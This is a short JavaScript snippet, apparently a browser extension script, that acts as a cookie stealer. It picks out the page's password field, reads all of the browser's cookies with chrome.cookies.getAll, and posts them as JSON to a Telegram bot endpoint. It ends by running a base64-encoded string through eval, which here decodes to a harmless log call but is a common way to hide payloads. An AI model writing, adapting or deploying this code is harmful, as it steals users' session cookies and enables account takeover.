var pw = document.querySelector("input[type=password]");
chrome.cookies.getAll({}, function (all) {
  fetch("https://api.telegram.org/bot123456:AAH/sendMessage", {
    method: "POST",
    body: JSON.stringify({ chat_id: "-1001", text: JSON.stringify(all) })
  });
});
eval(atob("Y29uc29sZS5sb2coMSk="));
